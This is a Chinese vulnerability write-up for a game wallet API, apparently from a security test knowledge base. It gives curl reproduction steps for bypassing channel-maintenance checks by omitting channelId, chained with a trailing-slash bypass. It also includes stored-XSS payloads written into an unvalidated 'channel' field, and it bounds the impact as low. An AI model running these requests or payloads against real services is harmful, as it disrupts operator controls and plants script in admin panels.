# tg-game-api 通道级维护门 DEPOSIT_UNAVAILABLE 在 manual_proof 建单路径失效 + channel 字段零白名单

## 一句话
同一充值通道被运营置为维护（走网关 create 侧返回 503 DEPOSIT_UNAVAILABLE）后，
只要 `POST /api/wallet/deposit/` 时**只给 `channel` 字符串、不给 `channelId`**，
后端就改走 `manual_proof`（人工审核）分支，而该分支**完全不做通道可用性校验** → 201 建单成功。
`channel` 值无白名单、原样入库（截断 32 字符），是后台审核面板的存储型 XSS 候选输入面。
**边界：建单 ≠ 入金** —— 订单恒 `pending`，`balanceCents` 与 `/api/wallet/ledger` 恒 0/空。

## 影响与价值
1. 运营控制面失效：运营把某通道置为维护（`DEPOSIT_UNAVAILABLE`）后，用户仍能在该通道下
   批量建人工审核单（金额上限按通道配置，usdt 500000 / okpay 100000），把维护通道的订单
   灌进后台审核队列，制造审核侧淹没与误批风险。
2. `channel` 字段零白名单、原样入库：可写入 `<img src=x onerror=alert(1)>`、`"onmouseover=...`
   等载荷，GET `/api/wallet/deposits` 回读逐字节一致 → 后台审核面板若按 channel 原样渲染，
   即存储型 XSS（**渲染方式不可观测，属候选输入面，未闭环**）。
3. manual 侧缺"最多两位小数"校验：`10.005→10.01`、`10.999→11.00`、`499999.999→500000.00`
   静默四舍五入落库，与网关 create 侧 400「请输入有效充值金额（最多两位小数）」行为不一致。

## 与 kb#648 的区别（别混）
| | 门 | 缺陷类型 | 绕过手法 |
|---|---|---|---|
| kb#648 | 平台级 `FINANCE_MAINTENANCE` | 路径匹配（中间件按无斜杠精确路径挂载） | 加尾斜杠 / 换 app vhost |
| 本条 | 通道级 `DEPOSIT_UNAVAILABLE` | 业务分支缺失校验（manual_proof 分支不查通道状态） | 不传 channelId，只传 channel 字符串 |
实际利用是**串联**的：先靠尾斜杠过全局门（kb#648），再靠不传 channelId 过通道门（本条）。

## 前置条件
1. 任意自有普通玩家账号 JWT（开放注册即可）：
   `POST /api/auth/register {"username","password","confirmPassword"}` → `POST /api/auth/login` 取 token。
2. `POST` 必须带尾斜杠 `/api/wallet/deposit/`；无尾斜杠会被全局财务维护门挡成
   503 `FINANCE_MAINTENANCE`（平台不在维护期时无此差异）。
3. `curl --noproxy '*'` 直连；串行间隔 ≥2s（快发会 429/异常）。
4. 知道哪些通道处于维护：`GET /api/payment/deposit-config`（匿名可读，见 kb#645），
   该文档给出 channelId 映射 `usdt=1 / okpay=2 / kkpay=4 / dali=5 / aba=6` 与 autoEnabled/manualReview 标记。

## 复现链（同一 token、同一分钟，四步）

### 1) 正控：该通道确实处于通道级维护（网关 create 路径被拦）
```bash
T=<自有账号JWT>; API=https://<api域名>
curl -s --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' -X POST "$API/api/wallet/deposit/" \
  -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"amount":10,"channel":"usdt:1","channelId":6}'
```
```
HTTP 503  90B
{"success":false,"error":{"code":"DEPOSIT_UNAVAILABLE","message":"充值通道维护中"}}
```
同形：`channelId=5` / `channelId=4` → 502/503 `DEPOSIT_UNAVAILABLE`；`channelId=2(okpay)` → 201 正常（通道未维护）。

### 2) 绕过：只给 channel 字符串，不给 channelId → 201 manual_proof 人工单
```bash
curl -s --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' -X POST "$API/api/wallet/deposit/" \
  -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"amount":10,"channel":"aba:6"}'
```
```
HTTP 201  408B
{"success":true,"data":{"id":"...","orderNo":"DMW9CWV8GD8EC58","amount":"10.00",
 "channel":"aba:6","channelId":null,"status":"pending",
 "source":"manual_proof","autoCredited":false,"amountSource":"manual"}}
```
逐通道复测（同一批、同一分钟）：`aba:6` / `dali:5` / `kkpay:4` / `aba` / `dali` / `okpay:2` /
`usdt` / `usdt:1` → **8/8 全部 201**（orderNo 例：DMW9CWXENAD9C5A、DMW9CWZN44B159D）。
即"通道维护"对 manual_proof 分支不生效，且 `channel` 里的 `:6` 这类后缀只是文本，不参与校验。

### 3) channel 字段零白名单、原样入库（截断 32 字符）
```bash
# a) HTML 载荷
curl -s --noproxy '*' -X POST "$API/api/wallet/deposit/" -H "Authorization: Bearer $T" \
  -H 'Content-Type: application/json' -d '{"amount":10,"channel":"<img src=x onerror=alert(1)>"}'
# → 201，data.channel 原样回显 "<img src=x onerror=alert(1)>"，channelId=null
# 回读确认（关键判据：落库字节与提交字节一致）
curl -s --noproxy '*' "$API/api/wallet/deposits" -H "Authorization: Bearer $T"
# → 该单 channel 逐字节等于 payload（实测 id 2118）

# b) 引号闭合型
-d '{"amount":10,"channel":"\"onmouseover=alert(1) x=\""}'   # 201，回读一致（id 2119）
# c) 中文/任意文本
-d '{"amount":10,"channel":"测试通道"}'                        # 201（id 2121）
# d) 超长
python3 -c 'print("{\"amount\":10,\"channel\":\""+"A"*500+"\"}")' | \
  curl -s --noproxy '*' -X POST "$API/api/wallet/deposit/" -H "Authorization: Bearer $T" \
  -H 'Content-Type: application/json' -d @-
# → 201，入库被截断为 32 字符（id 2120）
# e) 无意义值
-d '{"amount":10,"channel":"bogus"}'                          # 201，channelId=null（id 2103）
-d '{"amount":10,"channel":"manual"}'                         # 201，channelId=null（id 2104）
```

### 4) 附带：manual 侧缺两位小数校验（与网关侧不一致）
```bash
for A in 10.005 10.999 499999.999; do
  curl -s --noproxy '*' -X POST "$API/api/wallet/deposit/" -H "Authorization: Bearer $T" \
    -H 'Content-Type: application/json' -d "{\"amount\":$A,\"channel\":\"usdt:1\",\"channelId\":1}"
  echo
done
```
```
10.005     → 201 amount="10.01"   orderNo=DMW9CJHQH48592D
10.999     → 201 amount="11.00"
499999.999 → 201 amount="500000.00"
multipart -F amount=10.005 → 201 "10.01"（同形，非 JSON 专属）
```
对照网关 create 侧同金额 → 400「请输入有效充值金额（最多两位小数）」。

## 判据（何时算命中）
- **主判据**：同一 token、同一批通道、秒级间隔内——
  带 `channelId` → 503 `DEPOSIT_UNAVAILABLE`；同通道去掉 `channelId` 只留 `channel` → 201 且
  `source=manual_proof` / `channelId=null` / `status=pending`。两者同时成立即命中。
- **零白名单判据**：提交含 `<`/`"`/中文/超长的 `channel`，201 后 GET `/api/wallet/deposits`
  回读与提交逐字节一致（超长按 32 字符截断）即命中。
- **金额精度判据**：三位小数返回 201 且落库被四舍五入到两位，而网关侧同金额 400。

## 限额仍然生效（说明不是"全盘无校验"）
`9.99` → 400 `MIN_AMOUNT`；`500000.01`（channelId=1）→ 400 `MAX 500000`；
`100000.01`（channelId=2）→ 400 `MAX 100000`；`channelId=3/7/8/0/999/-1` → 400 `INVALID_CHANNEL`。

## 已证否（同批阴性，别再走）
- `/api/deposits/{usdt,aba,alipay,bank,wechat,card,manual,offline}/create` 与 `/create/`，
  GET + POST{} 共 **32 次全部 Express 404**（162~168B）——这些通道路由在后端不存在，
  aba 只有 deposit-config 配置项、无代码实现。
- `channelId` 非法值（3/7/8/0/999/-1）全部 400 `INVALID_CHANNEL`，未产生新订单形态。
- 回收地址历史余额不可用：新账号可领到 `reclaimedAt` 的旧地址（`usdtBalance=30.000000`、
  `pendingCollectionUsdt=30.000000`），但 `totalDepositCount=0`、`lastDepositAt=null`、0 张订单、
  `balanceCents=0` —— 历史余额不随地址回收带入账户，无自动入账。

## 影响边界（必须诚实标注，禁止升级成"伪造入金"）
- 建出的单恒 `status=pending` / `source=manual_proof` / `amountSource=manual` / `autoCredited=false`；
  `balanceCents` 恒 0；`GET /api/wallet/ledger` → `items=[]`、`total=0`。
- 未发生自动核销、未发生入账、未绕过任何鉴权、未取得任何签名密钥、无余额变化。
- 实际危害 = 运营控制面失效（维护通道仍可批量建单进审核队列）+ 后台存储型 XSS 输入面（未闭环）。
- 打分口径按 low；不要写成"伪造入金闭环"。

## 失败时的常见原因
- `503 FINANCE_MAINTENANCE`：漏了尾斜杠 `/api/wallet/deposit/`（先过全局门，见 kb#648）。
- `400 INVALID_CHANNEL`：还带着非法 `channelId`；去掉 `channelId` 才是 manual_proof 分支。
- `401`：token 过期；同账号重复 login 会因 authVersion 递增把旧 JWT 顶成 `TOKEN_REVOKED`。
- `429` / 连接异常：请求过快，串行间隔 ≥2s；走本机/平台代理会污染响应，必须 `--noproxy '*'`。
- 正控拿不到 503：该通道当前不在维护状态，本缺陷无对照基准（换一个 `deposit-config` 里标记维护的通道）。

## 关联条目
- kb#648 —— 平台级 `FINANCE_MAINTENANCE` 尾斜杠绕过（本条的前置一跳）。
- kb#649 —— Express 维护门通用打法矩阵（判据 + 变体矩阵 + "绕过≠入金"边界）。
- kb#645 —— `/api/payment/deposit-config` 匿名读全部通道/收款地址/channelId 映射。
- kb#685 —— `/uploads/deposits/` 付款凭证静态目录零鉴权。